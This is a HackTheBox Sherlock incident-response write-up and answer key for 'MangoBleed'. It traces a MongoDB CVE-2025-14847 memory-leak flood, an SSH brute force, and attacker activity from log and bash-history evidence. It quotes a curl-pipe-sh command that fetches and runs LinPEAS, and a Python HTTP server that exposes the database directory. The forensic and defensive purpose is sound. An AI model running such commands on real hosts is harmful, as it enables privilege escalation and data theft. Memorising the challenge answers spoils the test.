---
title: "HackTheBox — MangoBleed (Sherlock)"
machine: "MangoBleed"
image: /machines/mangobleed.png
platform: "HackTheBox"
kind: "sherlock"
difficulty: "Easy"
os: "Linux"
date: "2026-12-21"
tags: ["sherlock", "dfir", "linux", "mongodb", "cve-2025-14847", "memory-leak", "sshd", "linpeas", "exfiltration", "uac"]
summary: "A Very Easy UAC Linux triage Sherlock: MongoDB 8.0.16 is hammered by 37,630 CVE-2025-14847 \"MongoBleed\" memory-leak connections from 65.0.76.43, enabling credential discovery and an SSH brute-force/hands-on session as mongoadmin that runs Linpeas and serves /var/lib/mongodb on port 6969."
---

## Overview

**MangoBleed** is a Very Easy Linux DFIR/incident-response Sherlock. A UAC triage collection from `mongodbsync` contains `/var/log/mongodb/mongod.log`, Ubuntu authentication logs, bash histories, process and network snapshots, packages, and a bodyfile. The compromised service is a MongoDB **8.0.16** secondary server listening on `0.0.0.0:27017` with access control disabled.

The MongoDB log shows an enormous, tightly packed burst of connections from **65.0.76.43**: 37,630 accepted connections (and 37,630 matching ended records) in about 75 seconds. This is the signature of automated **CVE-2025-14847 ("MongoBleed")** probing — a zlib decompression length bug that allows unauthenticated reads of uninitialized server memory. The leaked memory exposed enough information for the attacker to learn/guess the `mongoadmin` password, brute-force SSH, and obtain an interactive session. Once on the host, the attacker ran Linpeas from memory and staged the MongoDB data directory with Python's HTTP server for exfiltration.

## Answers at a glance

| # | Task | Answer |
|---|---|---|
| 1 | CVE ID of the MongoDB vulnerability | `CVE-2025-14847` |
| 2 | Installed vulnerable MongoDB version | `8.0.16` |
| 3 | Attacker's remote IP in MongoDB logs | `65.0.76.43` |
| 4 | Earliest confirmed malicious MongoDB event | `2025-12-29 05:25:52` |
| 5 | Total malicious connection events (accepted + ended) | `75260` |
| 6 | Successful interactive hands-on remote access | `2025-12-29 05:40:03` |
| 7 | Command used to execute an in-memory privilege-escalation script | `curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh \| sh` |
| 8 | Target directory served by the Python web server | `/var/lib/mongodb` |

## Artifact, hashes, and extraction

`MangoBleed.zip` is protected with the Sherlock ZIP password `hacktheblue`. It expands to a standard UAC Linux triage tree (4,196 files, 100 MB uncompressed):

```bash
mkdir mangobleed && cd mangobleed
7z x -p'hacktheblue' ~/Downloads/MangoBleed.zip
cd uac-mongodbsync-linux-triage
find . -maxdepth 2 -type d | sort
```

Top-level triage sections include `[root]/`, `bodyfile/`, `hash_executables/`, `live_response/`, and `system/`. Important evidence files:

```text
[root]/var/log/mongodb/mongod.log       22.5 MB JSON-lines MongoDB log
[root]/var/log/auth.log                  32 KB Ubuntu auth/PAM/sshd log
[root]/var/log/syslog
[root]/etc/mongod.conf
[root]/home/mongoadmin/.bash_history
[root]/home/mongoadmin/.python_history
[root]/home/ubuntu/.bash_history
```

Hashes from the live artifact:

```text
241d52e434f89260628ca3f452e766eb4b0ba4ac3a51d349670bec414896396a  MangoBleed.zip
9299bcfffbea35d90b1fd7def60c75ef20ced6b5961c6f8e3fbfdc62fe3a8860  [root]/var/log/mongodb/mongod.log
71ab1331a087f2e07f6beee0ca496a01f55e2e06a2f776d41ee58b4c6b3a22b0  [root]/var/log/auth.log
808101bc5e1cdb94503b23bd014e714d3a0cfd3531190e9962e68ea2aaa81e70  [root]/home/mongoadmin/.bash_history
281bf7b997904ea024f126d160c5a2f3121e5d8681d92678c6fc1768c20446fd  [root]/etc/mongod.conf
```

## 1. CVE and MongoDB version (Tasks 1–2)

The scenario names the issue `MongoBleed`. That name corresponds to **CVE-2025-14847**, an unauthenticated MongoDB memory leak caused by a length mismatch in zlib-compressed wire messages. A compressed message claims a larger `uncompressedSize` than the data actually decompressed; MongoDB then parses the whole allocated buffer, including uninitialized bytes, as BSON field names and can return that memory to the client.

Affected/fixed MongoDB versions for this bug:

```text
8.2.x   affected 8.2.0–8.2.2      fixed 8.2.3
8.0.x   affected 8.0.0–8.0.16     fixed 8.0.17
7.0.x   affected 7.0.0–7.0.27     fixed 7.0.28
6.0.x   affected 6.0.0–6.0.26     fixed 6.0.27
5.0.x   affected 5.0.0–5.0.31     fixed 5.0.32
```

The first and last server starts in `mongod.log` both report the installed build:

```bash
grep -m1 'Build Info' [root]/var/log/mongodb/mongod.log
```

```json
"msg":"Build Info","attr":{"buildInfo":{"version":"8.0.16","gitVersion":"ba70b6a13fda907977110bf46e6c8137f5de48f6","openSSLVersion":"OpenSSL 3.0.13 30 Jan 2024",...}}
```

The package audit log and auth log confirm it was intentionally pinned during setup:

```bash
grep 'mongodb-org=' [root]/var/log/auth.log | head
```

```text
sudo: root : ... COMMAND=/usr/bin/apt install -y mongodb-org=8.0.16 mongodb-org-server=8.0.16 mongodb-org-shell=8.0.16 mongodb-org-mongos=8.0.16 mongodb-org-tools=8.0.16
```

`/etc/mongod.conf` exposes the database beyond localhost and leaves authorization off:

```yaml
net:
  port: 27017
  bindIp: 0.0.0.0
#security:
```

`mongod.log` also repeatedly warns: `Access control is not enabled for the database. Read and write access to data and configuration is unrestricted`.

- **Task 1 — CVE:** `CVE-2025-14847`
- **Task 2 — vulnerable version:** `8.0.16`

## 2. Attacker IP, first malicious event, and connection count (Tasks 3–5)

`mongod.log` is JSON-lines with UTC timestamps of the form `{"t":{"$date":"2025-12-29T05:25:52.743+00:00"},...}`. Parse every connection event and group by the `attr.remote` host:

```python
import json, collections, ipaddress

accepted, ended, other_remote = [], [], []
for line in open("[root]/var/log/mongodb/mongod.log", errors="replace"):
    try:
        e = json.loads(line)
    except json.JSONDecodeError:
        continue
    msg, attr = e.get("msg"), e.get("attr", {})
    remote = attr.get("remote")
    if msg == "Connection accepted":
        accepted.append((e["t"]["$date"], remote, attr.get("connectionId")))
    elif msg == "Connection ended":
        ended.append((e["t"]["$date"], remote, attr.get("connectionId")))
    elif remote:
        other_remote.append((e["t"]["$date"], remote, msg))

print("accepted:", len(accepted))
print("ended:   ", len(ended))
print("IPs:     ", collections.Counter(r.rsplit(":", 1)[0] for _, r, _ in accepted))
print("first accepted:", accepted[0])
print("last accepted: ", accepted[-1])
print("first ended:   ", ended[0])
print("last ended:    ", ended[-1])
```

Output:

```text
accepted: 37630
ended:    37630
IPs:      Counter({'65.0.76.43': 37630})
first accepted: ('2025-12-29T05:25:52.743+00:00', '65.0.76.43:35340', 1)
last accepted:  ('2025-12-29T05:27:07.159+00:00', '65.0.76.43:37290', 37630)
first ended:    ('2025-12-29T05:25:52.744+00:00', '65.0.76.43:35340', 1)
last ended:     ('2025-12-29T05:27:07.160+00:00', '65.0.76.43:37290', 37630)
```

Every remote connection in the entire log comes from **`65.0.76.43`**. Connection IDs run consecutively from `1` to `37630`. There are no normal remote clients in this acquisition; the first remote connection is already the exploit flood.

The earliest confirmed malicious event is the first attacker connection at **`2025-12-29 05:25:52.743 UTC`** — answer format `YYYY-MM-DD hh:mm:ss` gives `2025-12-29 05:25:52`.

For Task 5, the challenge hint warns that a MongoBleed detector script typically reports only `Connection accepted` records and does not account for `Connection ended`. The complete malicious event count is therefore both sides of every connection:

```text
37,630 Connection accepted
37,630 Connection ended
-------------------------------
75,260 malicious connection records for 65.0.76.43
```

Equivalently `grep -c '65\.0\.76\.43' mongod.log` returns `75260`; `grep -c '"msg":"Connection accepted"'` returns `37630`, and the ended count is identical. The 75-second burst probes offsets in the vulnerable zlib decompression path to leak heap memory in small pieces.

- **Task 3 — attacker IP:** `65.0.76.43`
- **Task 4 — exploitation began:** `2025-12-29 05:25:52`
- **Task 5 — total malicious connection events:** `75260`

## 3. From leaked credentials to SSH brute force and hands-on access (Task 6)

MongoDB's memory leak potentially exposed process memory containing credentials or password material for the local `mongoadmin` account created during server setup. About twelve minutes after the MongoDB flood, `auth.log` shows `65.0.76.43` brute-forcing SSH for that user.

The first phase is a high-concurrency password spray (many `pam_unix(sshd:auth): authentication failure` and `error: PAM: Authentication failure for mongoadmin from 65.0.76.43` lines) starting at **05:39:18**:

```text
2025-12-29T05:39:18.864074+00:00 ip-172-31-38-170 sshd[39814]: Received disconnect from 65.0.76.43 port 54962:11: Bye Bye [preauth]
2025-12-29T05:39:18.866641+00:00 ip-172-31-38-170 sshd[39814]: Disconnected from authenticating user mongoadmin 65.0.76.43 port 54962 [preauth]
2025-12-29T05:39:19.112894+00:00 ip-172-31-38-170 sshd[2152]: error: beginning MaxStartups throttling
2025-12-29T05:39:19.113009+00:00 ip-172-31-38-170 sshd[2152]: drop connection #10 from [65.0.76.43]:55068 on [172.31.38.170]:22 past MaxStartups
2025-12-29T05:39:19.381375+00:00 ip-172-31-38-170 sshd[39844]: pam_unix(sshd:auth): authentication failure; ... rhost=65.0.76.43 user=mongoadmin
...
```

At 05:39:24 one concurrent attempt obtains `Accepted keyboard-interactive/pam for mongoadmin from 65.0.76.43 port 55056 ssh2`, but that session opens and closes in **0.58 seconds** (`05:39:24.276` → `05:39:24.861`), consistent with an automated brute-force thread receiving a one-off success rather than a human session. Dozens of other failures continue in parallel and the remaining connections close through 05:39:25.

The sustained, interactive operator session begins one minute later:

```text
2025-12-29T05:40:03.475659+00:00 ip-172-31-38-170 sshd[39962]: Accepted keyboard-interactive/pam for mongoadmin from 65.0.76.43 port 46062 ssh2
2025-12-29T05:40:03.477802+00:00 ip-172-31-38-170 sshd[39962]: pam_unix(sshd:session): session opened for user mongoadmin(uid=1001) by mongoadmin(uid=0)
2025-12-29T05:40:03.486034+00:00 ip-172-31-38-170 systemd-logind[678]: New session 10 of user mongoadmin.
...
2025-12-29T05:42:03.072922+00:00 ip-172-31-38-170 sudo: pam_unix(sudo:auth): authentication failure; logname=mongoadmin uid=1001 ... tty=/dev/pts/0 ... user=mongoadmin
2025-12-29T05:42:04.018057+00:00 ip-172-31-38-170 sudo: mongoadmin : 1 incorrect password attempt ; TTY=pts/0 ; PWD=/home/mongoadmin ; USER=root ; COMMAND=list
...
2025-12-29T05:48:28.249844+00:00 ip-172-31-38-170 sshd[40027]: Received disconnect from 65.0.76.43 port 46062:11: disconnected by user
2025-12-29T05:48:28.250833+00:00 ip-172-31-38-170 sshd[39962]: pam_unix(sshd:session): session closed for user mongoadmin
```

This 8-minute 25-second session (`port 46062`) is the first plausible interactive hands-on session: the attacker tries `sudo -l` at 05:42, gets `1 incorrect password attempt`, and the bash history records the reconnaissance and exfiltration setup commands during that window. The challenge accepts **`2025-12-29 05:40:03`**.

- **Task 6 — interactive hands-on remote access:** `2025-12-29 05:40:03`

## 4. In-memory privilege-escalation script (Task 7)

The compromised Unix account's history is in `[root]/home/mongoadmin/.bash_history`:

```bash
cat [root]/home/mongoadmin/.bash_history
```

```text
ls -la
whoami
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
cd /data
cd ~
ls -al
cd /
ls
cd /var/lib/mongodb/
ls -la
cd ../
which zip
apt install zip
zip
cd mongodb/
python3
python3 -m http.server 6969
exit
```

The exact privilege-escalation reconnaissance command is the one-liner that downloads PEASS-ng's **LinPEAS** shell script over HTTPS and pipes it directly into `sh`, so the script runs from memory without writing `linpeas.sh` to disk:

```bash
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

The `-L` tells curl to follow GitHub's release redirect; the pipe to `sh` is the in-memory execution. It is not a successful root escalation by itself — it enumerates misconfigurations and privilege-escalation paths after the attacker's `sudo` attempt fails — but it is the exact command line requested.

- **Task 7 — in-memory script command:**

```bash
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

## 5. Collection target and Python HTTP server (Task 8)

The remainder of the history shows the attacker pivoting from host reconnaissance to data staging/exfiltration:

```text
cd /var/lib/mongodb/
ls -la
cd ../
which zip
apt install zip
zip
cd mongodb/
python3
python3 -m http.server 6969
exit
```

The attacker first enumerates `/var/lib/mongodb/` (MongoDB's configured `dbPath` in `/etc/mongod.conf`), checks whether `zip` is installed, installs it with `apt install zip`, then returns to the database directory (`cd mongodb/` from `/var/lib`) and launches Python's built-in HTTP server on TCP port **6969**. Because the working directory at that point is `/var/lib/mongodb`, `python3 -m http.server 6969` serves the MongoDB database directory over HTTP — the target data for exfiltration.

The command line/bodyfile and process snapshots corroborate the later `python3 -m http.server 6969` activity, and the attacker's `ls -la` in that folder shows the database files being staged.

- **Task 8 — directory targeted/served:** `/var/lib/mongodb`

## Attack timeline (UTC)

| Time (2025-12-29) | Source | Event |
|---|---|---|
| 05:04–05:22 | `auth.log` | Server build/setup: Ubuntu SSH on :22, MongoDB 8.0.16 installed pinned, `mongoadmin` created and added to sudo, root password changed, sshd restarted |
| 05:25:52.743 | `mongod.log` | First malicious TCP connection from `65.0.76.43` (connectionId 1) |
| 05:25:52–05:27:07 | `mongod.log` | CVE-2025-14847 memory-leak flood: 37,630 accepted + 37,630 ended events (75,260 total) |
| 05:39:18–05:39:25 | `auth.log` | SSH brute-force/spray against `mongoadmin` from `65.0.76.43` (MaxStartups throttling reached); automated one-off accepted session at 05:39:24 lasts 0.58 s |
| 05:40:03.475 | `auth.log` | Sustained interactive SSH login as `mongoadmin` from `65.0.76.43:46062` (session 10) |
| ~05:40–05:48 | bash history | `whoami`, `curl -L .../linpeas.sh \| sh`, browse `/data`, `/`, `/var/lib/mongodb` |
| 05:42:03–05:42:05 | `auth.log` | `sudo` password failure/list attempt by `mongoadmin`; root escalation not achieved via sudo |
| ~05:42–05:48 | bash history | `which zip`, `apt install zip`, return to `/var/lib/mongodb`, start `python3 -m http.server 6969` |
| 05:48:28 | `auth.log` | Interactive SSH session disconnects |
| 06:09:34 | `mongod.log` | mongod shutdown/restart during response/collection |

## Defensive takeaways

- **Patch MongoDB immediately.** CVE-2025-14847 affects MongoDB 8.0.0–8.0.16; upgrade 8.0.x to **8.0.17 or later** (or the fixed release for the deployed branch). This server was deliberately vulnerable at 8.0.16.
- **Never expose MongoDB with authorization disabled.** `bindIp: 0.0.0.0` plus commented-out `security:` turns a memory-disclosure bug into unauthenticated credential theft. Enable SCRAM authentication/roles, bind to loopback or a private interface, and firewall TCP/27017 to trusted application hosts only.
- **Alert on connection floods and short-lived connections.** 37,630 connections in ~75 seconds with nearly every connection opening and closing immediately is unmistakable automated exploitation. Rate-limit and anomaly-detect accepted/ended connection rates; MongoDB logs include `remote`, `connectionId`, and timing fields suitable for detection.
- **Treat leaked memory as credential compromise.** A MongoBleed leak can reveal process memory, environment data, and password material. Rotate `mongoadmin`, root, and any secrets in memory; prohibit SSH password/keyboard-interactive authentication for service accounts and enforce keys/MFA.
- **Detect SSH sprays and `sudo` from service accounts.** MaxStartups throttling, dozens of failures in parallel, and an automated 0.58-second "success" followed by a real 8-minute session are strong compromise indicators. `mongoadmin` should not be an interactive login user and should not have sudo.
- **Hunt for curl-pipe-shell and HTTP exfil.** A service account executing `curl -L <url> | sh` is a fileless PEASS-ng/Linpeas pattern. Alert on `python3 -m http.server` launched from data directories such as `/var/lib/mongodb`, unexpected `apt install zip`, and outbound HTTP from database servers. Block egress except approved package/database endpoints and isolate the host while preserving memory/log evidence.
- **Response:** take a fresh triage/memory image if possible, preserve `mongod.log`/`auth.log`/bodyfile, rotate exposed database and OS credentials, remove unauthorized SSH keys, rebuild or patch the server, and review whether MongoDB data was downloaded during the port-6969 window.

## References

- HackTheBox Sherlock — MangoBleed: <https://app.hackthebox.com/sherlocks/MangoBleed>
- CVE-2025-14847 — MongoDB zlib decompression uninitialized memory leak ("MongoBleed"); fixed in MongoDB 8.0.17, 8.2.3, 7.0.28, 6.0.27, 5.0.32
- OX Security advisory and MongoDB fix commit `505b660a14698bd2b5233bd94da3917b585c5728`
- MITRE ATT&CK — T1190 Exploit Public-Facing Application; T1110 Brute Force; T1059 Command and Scripting Interpreter; T1048 Exfiltration Over Alternative Protocol
